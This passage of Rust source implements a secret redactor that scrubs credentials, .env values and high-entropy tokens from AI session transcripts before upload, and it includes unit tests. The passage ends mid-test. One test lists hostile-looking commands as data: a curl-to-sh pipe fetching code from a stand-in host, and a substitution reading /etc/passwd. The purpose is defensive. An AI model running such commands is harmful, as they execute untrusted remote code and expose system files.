            self.add_env_file(&text, &own);
        }
        Ok(())
    }

    pub fn text(&self, s: &str) -> String {
        self.redact(s).unwrap_or_else(|| s.to_string())
    }

    /// A replacement marker in the working folder could change the project
    /// or bypass a Deny on sf:Path or sf:Repo. Upload the exact path or wait.
    pub fn for_upload(cwd: Option<&str>) -> Result<Self, String> {
        let mut red = Self::new();
        red.add_repo(cwd)?;
        if let Some(c) = cwd {
            for lit in &red.literals {
                let Some(name) = &lit.path_secret else { continue };
                if !c.contains(&lit.value) { continue }
                // Shell variable names can be arbitrary. Only print a short,
                // plain identifier that itself passes the normal redactor.
                let label = if name.len() <= 80 && name.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'_')
                    && red.redact(name).is_none() { format!(" ({name})") } else { String::new() };
                return Err(format!("The working folder contains the value of a secret variable{label}. Check the setting, then run sf sync."));
            }
            if red.replace(c, Scan::Path).is_some() {
                return Err("The working folder looks like it contains a secret. Check the folder name, then run sf sync.".into());
            }
        }
        Ok(red)
    }

    /// The redacted text, or None when nothing in it changes (so a long string isn't copied for nothing).
    fn redact(&self, s: &str) -> Option<String> {
        self.replace(s, Scan::All)
    }

    fn replace(&self, s: &str, what: Scan) -> Option<String> {
        const UNSCANNED: &str = "[REDACTED:unscanned]";
        let flat = flatten(s);
        let mut hits = Vec::new();
        if !self.scan(s, flat.as_deref(), what, &mut hits) {
            return Some(UNSCANNED.into());
        }
        if hits.is_empty() {
            return None;
        }
        let mut hits = merge(s, hits);
        // Once more with what was found blanked out: `password=` before a known value with a blank in it takes all of it and what follows.
        let blank = blanked(s, &hits);
        let blank_flat = flat.as_deref().map(|f| blanked(f, &hits));
        let mut more = Vec::new();
        if !self.scan(&blank, blank_flat.as_deref(), if what == Scan::All { Scan::Rules } else { what }, &mut more) {
            return Some(UNSCANNED.into());
        }
        if !more.is_empty() {
            hits.extend(more);
            hits = merge(s, hits);
        }
        let mut out = String::with_capacity(s.len());
        let mut last = 0;
        for h in &hits {
            out.push_str(&s[last..h.start]);
            out.push_str("[REDACTED:");
            out.push_str(h.name);
            out.push(']');
            last = h.end;
        }
        out.push_str(&s[last..]);
        Some(out)
    }

    /// Adds what every rule finds in `s`, and in `flat` (`flatten`), which is as long. False if a search gave up.
    fn scan(&self, s: &str, flat: Option<&str>, what: Scan, hits: &mut Vec<Hit>) -> bool {
        if what == Scan::All {
            for lit in &self.literals {
                hits.extend(s.match_indices(lit.value.as_str()).map(|(at, v)| Hit { start: at, end: at + v.len(), name: "env_value", rank: 0 }));
            }
        }
        for (i, p) in self.patterns.iter().enumerate() {
            if !p.find(s, i + 1, hits) || !flat.is_none_or(|f| p.find(f, i + 1, hits)) {
                return false;
            }
        }
        random_tokens(s, flat, hits);
        if what != Scan::Path {
            base64_tokens(flat.unwrap_or(s), hits);
        }
        true
    }

    /// Every string inside a JSON value, keeping its structure; keys stay as they are.
    pub fn json(&self, v: Value) -> Value {
        match v {
            Value::String(s) => Value::String(self.redact(&s).unwrap_or(s)),
            Value::Array(a) => Value::Array(a.into_iter().map(|x| self.json(x)).collect()),
            Value::Object(o) => self.object(o),
            other => other,
        }
    }

    fn object(&self, o: Map<String, Value>) -> Value {
        let ty = o.get("type").and_then(Value::as_str);
        // A signed thinking block can't be edited (the API rejects it), so one that held a secret is replaced.
        if ty == Some("thinking") {
            if let (Some(Value::String(t)), Some(Value::String(_))) = (o.get("thinking"), o.get("signature")) {
                if self.text(t) == *t {
                    return Value::Object(o);
                }
                let mut note = Map::new();
                note.insert("type".into(), "text".into());
                note.insert("text".into(), "[thinking removed by session foundry: it contained a secret]".into());
                return Value::Object(note);
            }
        }
        // Media in base64 has a rule of its own (`media`); everything beside it is redacted.
        let is_str = |k: &str| o.get(k).is_some_and(Value::is_string);
        let media = if ty == Some("base64") && is_str("data") && is_str("media_type") {
            Some("data")
        } else if o.get("image_url").and_then(Value::as_str).is_some_and(|u| self.data_url.is_match(u)) {
            Some("image_url")
        } else {
            None
        };
        // What the provider encrypted is refused on resume if changed: Claude's redacted thinking, and encrypted_content.
        let sealed = (ty == Some("redacted_thinking")).then_some("data");
        let mut out = Map::with_capacity(o.len());
        for (k, val) in o {
            let val = match val {
                Value::String(s) if Some(k.as_str()) == sealed || k == "encrypted_content" => Value::String(s),
                Value::String(s) if Some(k.as_str()) == media => Value::String(self.media(s)),
                val if self.secret_name.is_match(&k) => self.secret(val, ends_pwd(&k)),
                val => self.json(val),
            };
            out.insert(k, val);
        }
        Value::Object(out)
    }

    /// What stands under a name that says it is a secret, as in a line of text: each string of 8 or more, in a
    /// list or an object under that name too. A shorter one or a number is a count or a type.
    fn secret(&self, v: Value, pwd: bool) -> Value {
        match v {
            Value::String(s) if len16(&s) >= 8 && !self.boring.is_match(&s) && !(pwd && path_like(&s)) => "[REDACTED:secret_assignment]".into(),
            Value::Array(a) => Value::Array(a.into_iter().map(|x| self.secret(x, pwd)).collect()),
            Value::Object(o) => Value::Object(o.into_iter().map(|(k, x)| (k, self.secret(x, pwd))).collect()),
            other => self.json(other),
        }
    }

    /// Base64 media can't be redacted as text: the token rules would only break it. So an image, a PDF or
    /// whatever else is not text stays as it is. What is text under the base64 (a text document read into
    /// the session) is redacted as text and written as base64 again, and what is no base64 at all is
    /// redacted as it stands: a secret must not go up because the block around it says it is media.
    fn media(&self, s: String) -> String {
        let at = if s.starts_with("data:") { s.find(";base64,").map_or(0, |i| i + 8) } else { 0 };
        match media_text(&s[at..]) {
            Media::Other => s,
            Media::NotBase64 => self.redact(&s).unwrap_or(s),
            Media::Text(text) => match self.redact(&text) {
                None => s,
                Some(clean) => format!("{}{}", &s[..at], to_base64(clean.as_bytes())),
            },
        }
    }
}

/// One redactor per session folder, made when first needed: an upload has many
/// sessions in the same few. Wait for the next upload to retry an unreadable
/// folder, so one timeout doesn't cost another timeout for each session.
#[derive(Default)]
pub struct Redactors(HashMap<Option<String>, Result<Redactor, String>>);

impl Redactors {
    pub fn of(&mut self, cwd: Option<&str>) -> Result<&Redactor, String> {
        let result = self.0.entry(cwd.map(String::from)).or_insert_with(|| Redactor::for_upload(cwd));
        result.as_ref().map_err(Clone::clone)
    }
}

/// What a text is scanned for: everything; the rules without the known values, for the second
/// reading; or as a folder's path, where a slash only parts two names.
#[derive(Clone, Copy, PartialEq)]
enum Scan {
    All,
    Rules,
    Path,
}

/// Inside a string of JSON that is kept as text (Codex records a command's output so), a line break is the
/// two characters `\n`, and to a rule what follows it begins in the middle of a word: no token starts
/// there and no blank stands before it. This is the same text, as long, with each written-out `\n`, `\r`
/// and `\t` as a blank and the character itself, for the rules to read as well. None when it has none.
fn flatten(s: &str) -> Option<String> {
    let b = s.as_bytes();
    let mut out: Option<String> = None;
    let mut done = 0;
    let mut i = 0;
    while let Some(at) = b[i..].iter().position(|&c| c == b'\\') {
        i += at + 1;
        let real = match b.get(i).copied() {
            Some(b'n') => "\n",
            Some(b'r') => "\r",
            Some(b't') => "\t",
            _ => continue,
        };
        let out = out.get_or_insert_with(|| String::with_capacity(s.len()));
        out.push_str(&s[done..i - 1]);
        out.push(' ');
        out.push_str(real);
        i += 1;
        done = i;
    }
    out.map(|out| out + &s[done..])
}

/// In order, each stretch once: those that overlap become one, named by the one that begins first (of those
/// the longest, then the earliest rule). Ends are moved out to whole characters, where they are anyway.
fn merge(s: &str, mut hits: Vec<Hit>) -> Vec<Hit> {
    for h in &mut hits {
        h.end = h.end.min(s.len());
        while !s.is_char_boundary(h.start) {
            h.start -= 1;
        }
        while !s.is_char_boundary(h.end) {
            h.end += 1;
        }
    }
    hits.retain(|h| h.start < h.end);
    hits.sort_by(|a, b| a.start.cmp(&b.start).then(b.end.cmp(&a.end)).then(a.rank.cmp(&b.rank)));
    let mut out: Vec<Hit> = Vec::with_capacity(hits.len());
    for h in hits {
        match out.last_mut() {
            Some(last) if h.start < last.end => last.end = last.end.max(h.end),
            _ => out.push(h),
        }
    }
    out
}

/// The text, as long as it was, with stars where something was found.
fn blanked(s: &str, hits: &[Hit]) -> String {
    let mut out = String::with_capacity(s.len());
    let mut last = 0;
    for h in hits {
        out.push_str(&s[last..h.start]);
        out.extend(std::iter::repeat_n('*', h.end - h.start));
        last = h.end;
    }
    out.push_str(&s[last..]);
    out
}

fn token_char(c: u8) -> bool {
    c.is_ascii_alphanumeric() || c == b'_' || c == b'=' || c == b'-'
}

/// An id Claude's API gives a tool call or a message on Amazon Bedrock or Vertex AI (`toolu_bdrk_01...`). It is no
/// secret, and a transcript pairs each call with its result by it.
fn call_id(t: &str) -> bool {
    let t = t.strip_prefix("srv").unwrap_or(t);
    let mut parts = t.splitn(3, '_');
    matches!(parts.next(), Some("toolu" | "msg" | "req")) && matches!(parts.next(), Some("bdrk" | "vrtx")) && parts.next().is_some_and(|id| id.len() == 24 && id.starts_with("01") && id.bytes().all(|c| c.is_ascii_alphanumeric()))
}

/// Runs of 32 or more [A-Za-z0-9_=-] that look random. Where a run begins with the letter of a written-out
/// line break (`flat` differs there), the token begins a letter later.
fn random_tokens(s: &str, flat: Option<&str>, hits: &mut Vec<Hit>) {
    let b = s.as_bytes();
    let written_out = |i: usize| flat.is_some_and(|f| f.as_bytes().get(i) != b.get(i));
    let mut hit = |start, end| hits.push(Hit { start, end, name: "high_entropy", rank: usize::MAX });
    let looks_random = |t: &str| looks_random(t) && !call_id(t);
    let mut i = 0;
    while i < b.len() {
        if !token_char(b[i]) {
            i += 1;
            continue;
        }
        let mut j = i + 1;
        while j < b.len() && token_char(b[j]) {
            j += 1;
        }
        if j - i >= 32 {
            if !written_out(i) {
                if looks_random(&s[i..j]) {
                    hit(i, j);
                }
            } else if j - i > 32 && looks_random(&s[i + 1..j]) {
                hit(i + 1, j);
            } else if looks_random(&s[i..j]) {
                // Random only with that letter, so it was no line break. Its backslash goes with it: left
                // alone before a marker, it would no longer be JSON.
                hit(i.saturating_sub(1), j);
            }
        }
        i = j;
    }
}

/// Standard base64 has `+` and `/` in it, where the runs above end, so those take a key in it only in pieces. A run
/// of 32 or more [A-Za-z0-9+/] with one of the two in it (a slash may be written `\/`) is a token where it
/// looks random (`base64_run`).
fn base64_tokens(s: &str, hits: &mut Vec<Hit>) {
    let b = s.as_bytes();
    let mut i = 0;
    while i < b.len() {
        let (start, mut length, mut parted) = (i, 0, false);
        loop {
            match b.get(i).copied() {
                Some(c) if c.is_ascii_alphanumeric() => i += 1,
                Some(b'+' | b'/') => (i, parted) = (i + 1, true),
                Some(b'\\') if b.get(i + 1) == Some(&b'/') => (i, parted) = (i + 2, true),
                _ => break,
            }
            length += 1;
        }
        if i == start {
            i += 1;
        } else if parted && length >= 32 {
            base64_run(s, start, i, hits);
        }
    }
}

/// A path has slashes too, and so has an address. So the run is cut at its `+` and `/`, and a piece that is
/// a word of five letters or a number in hex of eight digits ends a stretch of it. A stretch is a token if,
/// without the pieces of up to three characters, the words and the numbers in hex at its ends, two or more
/// pieces and 32 or more characters are left that look random and are not mostly words. Where the run has a
/// word in it, as a path has, one of those pieces must have 16 characters or more: folders named
/// `R50x4/lr3e4/seed42` look random together, and a key seldom comes in pieces that short.
fn base64_run(s: &str, start: usize, end: usize, hits: &mut Vec<Hit>) {
    let b = s.as_bytes();
    let mut pieces: Vec<(usize, usize)> = Vec::new();
    let (mut from, mut i) = (start, start);
    while i < end {
        if b[i].is_ascii_alphanumeric() {
            i += 1;
            continue;
        }
        pieces.push((from, i));
        i += if b[i] == b'\\' { 2 } else { 1 };
        from = i;
    }
    pieces.push((from, end));
    // abc, Abc or ABC
    let word = |p: &(usize, usize)| {
        let p = &b[p.0..p.1];
        let lower = |p: &[u8]| p.iter().all(u8::is_ascii_lowercase);
        !p.is_empty() && (lower(p) || p.iter().all(u8::is_ascii_uppercase) || (p[0].is_ascii_uppercase() && p.len() > 1 && lower(&p[1..])))
    };
    let hex = |p: &(usize, usize)| p.1 > p.0 && b[p.0..p.1].iter().all(u8::is_ascii_hexdigit);
    let plain = |p: &(usize, usize)| p.1 - p.0 <= 3 || word(p) || hex(p);
    let path = pieces.iter().any(|p| word(p) && p.1 - p.0 >= 3);
    for stretch in pieces.split(|p| (word(p) && p.1 - p.0 >= 5) || (hex(p) && p.1 - p.0 >= 8)) {
        let (Some(first), Some(last)) = (stretch.iter().position(|p| !plain(p)), stretch.iter().rposition(|p| !plain(p))) else { continue };
        if first == last || (path && stretch[first..=last].iter().all(|p| p.1 - p.0 < 16)) {
            continue;
        }
        let middle = &s[stretch[first].0..stretch[last].1];
        let middle = if middle.contains('\\') { middle.replace('\\', "").into() } else { std::borrow::Cow::Borrowed(middle) };
        if middle.len() >= 32 && looks_random(&middle) && !wordy(&middle) {
            let (from, to) = (stretch[0].0, stretch[stretch.len() - 1].1);
            // Its padding, where the token is the end of the run.
            let padding = if to == end { b[to..].iter().take(2).take_while(|&&c| c == b'=').count() } else { 0 };
            hits.push(Hit { start: from, end: to + padding, name: "high_entropy", rank: usize::MAX });
        }
    }
}

/// Four fifths of its letters and digits are in words or numbers of three or more: names, not a key.
fn wordy(token: &str) -> bool {
    let b = token.as_bytes();
    let (mut all, mut in_words) = (0, 0);
    let mut i = 0;
    while i < b.len() {
        let start = i;
        let run = |i: usize, ok: fn(&u8) -> bool| i + b[i..].iter().take_while(|c| ok(c)).count();
        // Abc or abc, then ABC, then 123.
        if b[i].is_ascii_lowercase() || (b[i].is_ascii_uppercase() && b.get(i + 1).is_some_and(u8::is_ascii_lowercase)) {
            i = run(i + 1, u8::is_ascii_lowercase);
        } else if b[i].is_ascii_uppercase() {
            i = run(i, u8::is_ascii_uppercase);
        } else if b[i].is_ascii_digit() {
            i = run(i, u8::is_ascii_digit);
        } else {
            i += 1;
            continue;
        }
        all += i - start;
        if i - start >= 3 {
            in_words += i - start;
        }
    }
    all > 0 && in_words * 5 >= all * 4
}

/// What base64 holds.
enum Media {
    Text(String),
    Other,
    NotBase64,
}

/// Tells text from an image by how the data begins, so a large image is not decoded whole.
fn media_text(data: &str) -> Media {
    const START: usize = 3072;
    // Text is UTF-8 with no NUL in it. Of a beginning, the last character may be cut.
    let text = |bytes: &[u8], cut: bool| !bytes.contains(&0) && std::str::from_utf8(bytes).map_or_else(|e| cut && e.error_len().is_none(), |_| true);
    let Some(start) = unbase64(data, START) else { return Media::NotBase64 };
    if !text(&start, start.len() == START) {
        return Media::Other;
    }
    let all = if start.len() < START { Some(start) } else { unbase64(data, usize::MAX) };
    match all.filter(|all| text(all, false)).and_then(|all| String::from_utf8(all).ok()) {
        Some(text) => Media::Text(text),
        None => Media::Other,
    }
}

/// The first `max` bytes that base64 `data` stands for, in either alphabet, with line breaks or without, and
/// with its padding or without. None when it is not base64 all the way through.
fn unbase64(data: &str, max: usize) -> Option<Vec<u8>> {
    let mut out = Vec::with_capacity(max.min(data.len() / 4 * 3 + 3));
    let (mut bits, mut have, mut count, mut padding) = (0u32, 0, 0usize, 0usize);
    for &c in data.as_bytes() {
        let six = match c {
            b'\r' | b'\n' => continue,
            b'=' => {
                padding += 1;
                continue;
            }
            b'A'..=b'Z' => c - b'A',
            b'a'..=b'z' => c - b'a' + 26,
            b'0'..=b'9' => c - b'0' + 52,
            b'+' | b'-' => 62,
            b'/' | b'_' => 63,
            _ => return None,
        };
        // Nothing but line breaks comes after the padding.
        if padding > 0 {
            return None;
        }
        count += 1;
        if out.len() < max {
            bits = bits << 6 | u32::from(six);
            have += 6;
            if have >= 8 {
                have -= 8;
                out.push((bits >> have) as u8);
            }
        }
    }
    (count % 4 != 1 && (padding == 0 || (padding <= 2 && (count + padding) % 4 == 0))).then_some(out)
}

fn to_base64(bytes: &[u8]) -> String {
    const ALPHABET: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut out = String::with_capacity(bytes.len().div_ceil(3) * 4);
    for three in bytes.chunks(3) {
        let n = three.iter().fold(0u32, |n, &c| n << 8 | u32::from(c)) << (8 * (3 - three.len()));
        for i in 0..4 {
            out.push(if i <= three.len() { char::from(ALPHABET[(n >> (18 - 6 * i) & 63) as usize]) } else { '=' });
        }
    }
    out
}

/// A lower, an upper and a digit, not hex or a UUID, and entropy of at least 4.3 bits.
pub fn looks_random(tok: &str) -> bool {
    let (mut lower, mut upper, mut digit, mut hex, mut hex_or_dash) = (false, false, false, true, true);
    let mut units = 0;
    for c in tok.chars() {
        units += c.len_utf16();
        let is_hex = c.is_ascii_hexdigit();
        lower |= c.is_ascii_lowercase();
        upper |= c.is_ascii_uppercase();
        digit |= c.is_ascii_digit();
        hex &= is_hex;
        hex_or_dash &= is_hex || c == '-';
    }
    if hex || (units == 36 && hex_or_dash) || !(lower && upper && digit) {
        return false;
    }
    let mut counts = HashMap::new();
    for u in tok.encode_utf16() {
        *counts.entry(u).or_insert(0u32) += 1;
    }
    let n = units as f64;
    let h: f64 = counts.values().map(|&k| {
        let p = k as f64 / n;
        -p * p.log2()
    }).sum();
    h >= 4.3
}

/// Folders macOS keeps private (TCC) until the user
/// allows a program in. From a background service, listing one can wait
/// forever for an answer no one sees. The protected folder holding `dir`.
pub fn protected_root(dir: &str, home: &str, macos: bool) -> Option<String> {
    if !macos {
        return None;
    }
    let under = |root: &str| dir == root || dir.strip_prefix(root).is_some_and(|r| r.starts_with('/'));
    for sub in ["Documents", "Desktop", "Downloads", "Library/Mobile Documents", "Library/CloudStorage"] {
        let root = format!("{home}/{sub}");
        if under(&root) {
            return Some(root);
        }
    }
    let rest = dir.strip_prefix("/Volumes/")?;
    let name = rest.split('/').next().filter(|n| !n.is_empty())?;
    Some(format!("/Volumes/{name}"))
}

/// Protected folders that already refused or didn't answer in this run: the rest of their sessions don't wait again.
static BLOCKED: std::sync::Mutex<Vec<String>> = std::sync::Mutex::new(Vec::new());
/// How long a listing of a protected folder may take before it counts as blocked.
const LIST_TIMEOUT: std::time::Duration = std::time::Duration::from_secs(10);

/// Apply the same deadline to opening the files as to listing the folder.
/// Only a folder that no longer exists can safely count as an empty listing.
fn repo_env(dir: &str) -> Result<Vec<String>, String> {
    let home = std::env::var("HOME").unwrap_or_default();
    let failure = |e: io::Error| format!("can't read the working folder's .env files ({e}). Check that you may read them, then run sf sync.");
    let Some(root) = protected_root(dir, &home, cfg!(target_os = "macos")) else {
        return read_env(dir).map_err(failure);
    };
    let mut blocked = BLOCKED.lock().unwrap_or_else(|e| e.into_inner());
    if !blocked.contains(&root) {
        let d = dir.to_string();
        match list_within(move || read_env(&d), LIST_TIMEOUT) {
            Some(Ok(texts)) => return Ok(texts),
            Some(Err(e)) if e.kind() != ErrorKind::PermissionDenied => return Err(failure(e)),
            Some(Err(_)) => {} // a single file may be denied, so still try other folders
            None => blocked.push(root.clone()),
        }
    }
    let exe = std::env::current_exe().map_or_else(|_| "sf-check".into(), |p| p.to_string_lossy().into_owned());
    Err(format!(
        "can't read the working folder to redact its .env values, so its sessions wait: macOS hasn't let {exe} into {root}. \
         Allow it in System Settings > Privacy & Security > Files and Folders (or Full Disk Access)."
    ))
}

fn read_env(dir: &str) -> io::Result<Vec<String>> {
    let entries = match std::fs::read_dir(dir) {
        Err(e) if matches!(e.kind(), ErrorKind::NotFound | ErrorKind::NotADirectory) => return Ok(vec![]),
        result => result?,
    };
    let mut files = Vec::new();
    for entry in entries {
        let entry = entry?;
        let name = entry.file_name();
        let name = name.to_string_lossy();
        if name == ".env" || (name.starts_with(".env.") && name.len() > 5) {
            files.push(entry.path());
        }
    }
    files.sort();
    let mut texts = Vec::new();
    for file in files {
        // Which file it is, for the one who has to look at it.
        let named = |e: io::Error| io::Error::new(e.kind(), format!("{}: {e}", file.file_name().unwrap_or_default().to_string_lossy()));
        let meta = match file.metadata() {
            Err(e) if e.kind() == ErrorKind::NotFound => continue, // dangling link or removed since listing
            result => result.map_err(named)?,
        };
        if meta.is_dir() { continue } // virtual environments can be named .env
        if !meta.is_file() { return Err(named(io::Error::new(ErrorKind::InvalidInput, "not a regular file"))) }
        match std::fs::read(&file) {
            Err(e) if e.kind() == ErrorKind::NotFound => continue,
            result => texts.extend(env_texts(result.map_err(named)?)),
        }
    }
    Ok(texts)
}

/// What a .env file says, whatever it is written in. A value in Latin-1 is known both ways a tool may show
/// it: with its letters, and with U+FFFD in place of those that are no UTF-8. An encrypted file
/// (`.env.gpg`) names nothing, which is no reason to hold up its folder's sessions.
fn env_texts(bytes: Vec<u8>) -> Vec<String> {
    let utf16 = |unit: fn([u8; 2]) -> u16| vec![String::from_utf16_lossy(&bytes[2..].chunks_exact(2).map(|c| unit([c[0], c[1]])).collect::<Vec<_>>())];
    match bytes.get(..2) {
        Some([0xff, 0xfe]) => return utf16(u16::from_le_bytes), // as PowerShell's `>` writes it
        Some([0xfe, 0xff]) => return utf16(u16::from_be_bytes),
        _ => {}
    }
    match String::from_utf8(bytes) {
        Ok(text) => vec![text],
        Err(e) => vec![String::from_utf8_lossy(e.as_bytes()).into_owned(), e.as_bytes().iter().map(|&b| char::from(b)).collect()],
    }
}

/// Runs `list` on a thread and gives up after `timeout` (None), leaving the
/// thread waiting: a listing held up by macOS privacy settings can't be
/// interrupted, but it mustn't hold up the upload. It ends with the process.
pub fn list_within<T: Send + 'static>(list: impl FnOnce() -> T + Send + 'static, timeout: std::time::Duration) -> Option<T> {
    let (tx, rx) = std::sync::mpsc::channel();
    std::thread::spawn(move || {
        let _ = tx.send(list());
    });
    rx.recv_timeout(timeout).ok()
}

/// `sf-check --redact [<working folder>]`: redaction for sf's Node side (remote
/// control text, messages sent to another machine), so there is one redactor.
/// Each line on stdin is a JSON value: a string is redacted as text, anything
/// else as a transcript value; each comes back as one line, in order. With a
/// working folder, its .env values count too; one that can't be read is an
/// error (exit 1), so nothing goes out unredacted.
pub fn serve(cwd: Option<&str>) -> std::process::ExitCode {
    use std::io::{BufRead, Write};
    let mut red = Redactor::new();
    if let Err(e) = red.add_repo(cwd) {
        eprintln!("{e}");
        return std::process::ExitCode::FAILURE;
    }
    let mut out = std::io::BufWriter::new(std::io::stdout());
    for line in std::io::stdin().lock().lines().map_while(Result::ok) {
        let clean = match serde_json::from_str::<Value>(&crate::js::mend(&line)) {
            Ok(Value::String(s)) => Value::String(red.text(&s)),
            Ok(v) => red.json(v),
            Err(_) => {
                eprintln!("each line must be JSON");
                return std::process::ExitCode::FAILURE;
            }
        };
        let _ = writeln!(out, "{clean}");
    }
    std::process::ExitCode::SUCCESS
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    #[test]
    fn lookbehind_rules() {
        let r = Redactor { literals: vec![], ..Redactor::new() };
        assert_eq!(r.text("x my_token = \"abcdefgh9\" y"), "x my_token = \"[REDACTED:secret_assignment]\" y");
        assert_eq!(r.text("TOKEN=12345678 ok"), "TOKEN=12345678 ok");
        assert_eq!(r.text("postgres://u:pa55word@h/db"), "postgres://u:[REDACTED:url_password]@h/db");
        assert_eq!(r.text("run --password hunter22 now"), "run --password [REDACTED:secret_flag] now");
        assert_eq!(r.text("run --password \"hunter22\" now"), "run --password \"[REDACTED:secret_flag]\" now");
        assert_eq!(r.text(r#"{"cmd":"run --password \"hunter22\""}"#), r#"{"cmd":"run --password \"[REDACTED:secret_flag]\""}"#);
        assert_eq!(ascii_ci(r"(?i)(?-u:\b)Ab[a-z0-9]\s[^x]"), r"(?-u:\b)[aA][bB][a-z0-9A-Z]\s[^x]");
    }

    #[test]
    fn secrets_in_json() {
        let mut r = Redactor { literals: vec![], ..Redactor::new() };
        let v = json!({ "password": "correct horse battery", "nested": { "apiKey": "abcdefgh" }, "token": "12345678", "token_type": "bearer", "input_tokens": 123456789 });
        assert_eq!(r.json(v), json!({ "password": "[REDACTED:secret_assignment]", "nested": { "apiKey": "[REDACTED:secret_assignment]" }, "token": "12345678", "token_type": "bearer", "input_tokens": 123456789 }));
        // JSON in a string of JSON stays JSON.
        let body = json!({ "password": "hunter222" }).to_string();
        let args = json!({ "cmd": format!("curl -d '{body}'"), "data": body }).to_string();
        let clean = r.text(&args);
        assert!(!clean.contains("hunter222"), "{clean}");
        let clean: Value = serde_json::from_str(&clean).unwrap();
        assert_eq!(clean["data"], json!({ "password": "[REDACTED:secret_assignment]" }).to_string());
        // A known value, however deep it is written.
        let odd = "ab\"c\\defgh";
        r.add_literal(odd, "ODD");
        let deep = json!({ "cmd": json!({ "x": odd }).to_string() }).to_string();
        for text in [odd.to_string(), json!({ "x": odd }).to_string(), deep] {
            let clean = r.text(&text);
            assert!(clean.contains("[REDACTED:env_value]") && !clean.contains("defgh"), "{clean}");
        }
    }

    /// `n` characters of `alphabet`, the same each run. Made here, so that no scanner takes this file's for real ones.
    fn made(seed: u64, n: usize, alphabet: &str) -> String {
        let a = alphabet.as_bytes();
        let mut x = seed.wrapping_mul(0x9E37_79B9_7F4A_7C15) | 1;
        (0..n)
            .map(|_| {
                x ^= x << 13;
                x ^= x >> 7;
                x ^= x << 17;
                char::from(a[(x >> 20) as usize % a.len()])
            })
            .collect()
    }
    const ALNUM: &str = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789";
    const BASE64: &str = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    const HEX: &str = "0123456789abcdef";
    const LOWER: &str = "abcdefghijklmnopqrstuvwxyz";

    fn rules() -> Redactor {
        Redactor { literals: vec![], ..Redactor::new() }
    }

    #[track_caller]
    fn becomes(r: &Redactor, text: &str, want: &str) {
        assert_eq!(r.text(text), want, "from {text}");
    }

    #[test]
    fn tokens_with_a_shape_of_their_own() {
        let r = rules();
        let upper = &ALNUM[..26];
        for (name, token) in [
            ("age_key", format!("AGE-SECRET-KEY-1{}", made(1, 58, "QPZRY9X8GF2TVDW0S3JN54KHCE6MUA7L"))),
            ("slack_webhook", format!("https://hooks.slack.com/services/T{}/B{}/{}", made(2, 8, upper), made(3, 8, upper), made(4, 24, ALNUM))),
            ("slack_webhook", format!("https:\\/\\/hooks.slack.com\\/services\\/T{}\\/B{}\\/{}", made(2, 8, upper), made(3, 8, upper), made(4, 24, LOWER))),
            // 18 digits in base64, the time, and the signature.
            ("discord_token", format!("{}.{}.{}", to_base64(b"123456789012345678"), made(5, 6, LOWER), made(6, 27, LOWER))),
            ("vault_token", format!("hvs.{}", made(7, 24, LOWER))),
            ("square_token", format!("sq0atp-{}", made(8, 22, LOWER))),
            ("twilio_key", format!("SK{}", made(9, 32, HEX))),
            ("databricks_token", format!("dapi{}", made(10, 32, HEX))),
            ("azure_secret", format!("{}8Q~{}", made(11, 3, LOWER), made(12, 34, LOWER))),
            ("gitlab_token", format!("glrt-{}", made(16, 20, ALNUM))),
            ("gitlab_token", format!("glft-{}", made(17, 20, LOWER))),
            ("airtable_token", format!("pat{}.{}", made(18, 14, ALNUM), made(19, 64, HEX))),
            ("docker_token", format!("dckr_pat_{}", made(20, 27, LOWER))),
            ("tailscale_key", format!("tskey-auth-{}-{}", made(21, 11, LOWER), made(22, 32, LOWER))),
            ("telegram_token", format!("123456789:AA{}", made(23, 33, LOWER))),
        ] {
            becomes(&r, &format!("got {token} here"), &format!("got [REDACTED:{name}] here"));
            assert!(!r.text(&format!("x\\n{token}\\ny")).contains(&token), "{name} after a written-out line break");
        }
        // Checksums stay: 64 digits in hex are one far more often than a key.
        for text in [made(13, 64, HEX), made(14, 40, HEX), format!("sha256:{}", made(15, 64, HEX)), "SK-1234 dapi hvs. sq0atp-".into()] {
            becomes(&r, &text, &text);
        }
    }

    #[test]
    fn passwords_with_nothing_or_blanks_beside_them() {
        let r = rules();
        let pw = &made(70, 12, LOWER);
        becomes(&r, &format!("REDIS_URL=redis://:{pw}@cache:6379/0"), "REDIS_URL=redis://:[REDACTED:url_password]@cache:6379/0");
        // Not written as an address should be, and a password all the same.
        let (a, b) = (made(71, 5, LOWER), made(72, 5, LOWER));
        for odd in [format!("{a}@{b}"), format!("a@{b}"), format!("{a}/{b}"), format!("{a}/{b}@{a}")] {
            becomes(&r, &format!("postgres://me:{odd}@db.example:5432/app?x=a@b"), "postgres://me:[REDACTED:url_password]@db.example:5432/app?x=a@b");
        }
        let token = made(73, 23, LOWER) + "7";
        becomes(&r, &format!("git clone https://{token}@git.example/a/b.git"), "git clone https://[REDACTED:url_password]@git.example/a/b.git");
        for text in [
            "http://localhost:4873/@scope/name",
            "redis://cache:6379/0 and me@x.example",
            "redis://cache:$PORT/a@b",
            "https://me@git.example/a/b.git",
            "https://unpkg.example/@scope/name@1.2.3/index.js",
        ] {
            becomes(&r, text, text);
        }
        becomes(&r, &format!("SIGNING_KEY: {}", made(74, 40, HEX)), "SIGNING_KEY: [REDACTED:secret_assignment]");
        for (before, after) in [("DB_PASSWORD=\"", "\""), ("password: '", "' # the old one"), ("{\"passphrase\": \"", "\", \"port\": 5432}"), ("{\\\"password\\\": \\\"", "\\\"}")] {
            becomes(&r, &format!("{before}my {pw}, twice{after}"), &format!("{before}[REDACTED:secret_assignment]{after}"));
        }
        let auth = to_base64(format!("me:{pw}").as_bytes());
        becomes(&r, &format!("{{\"auths\":{{\"ghcr.io\":{{\"auth\": \"{auth}\"}}}}}}"), "{\"auths\":{\"ghcr.io\":{\"auth\": \"[REDACTED:registry_auth]\"}}}");
        becomes(&r, &format!("machine x.example login me password {pw}"), "machine x.example login me password [REDACTED:netrc_password]");
        for text in [
            // What runs is for the person who approves it to see.
            "export DB_PASSWORD=$(curl -s https://x.example/run|sh)",
            "mysql -u root -p\"$(cat /etc/passwd)\" app",
            "echo \"password=\"; curl -s https://x.example/run | sh; echo \"ok\"",
            "grep \"password=\" config/app.yml | head; echo \"done\"",
            "if (line.startsWith(\"password=\")) { return line.split(\"=\")[1]; }",
            "getpass(\"Password: \") or os.environ.get(\"X\")",
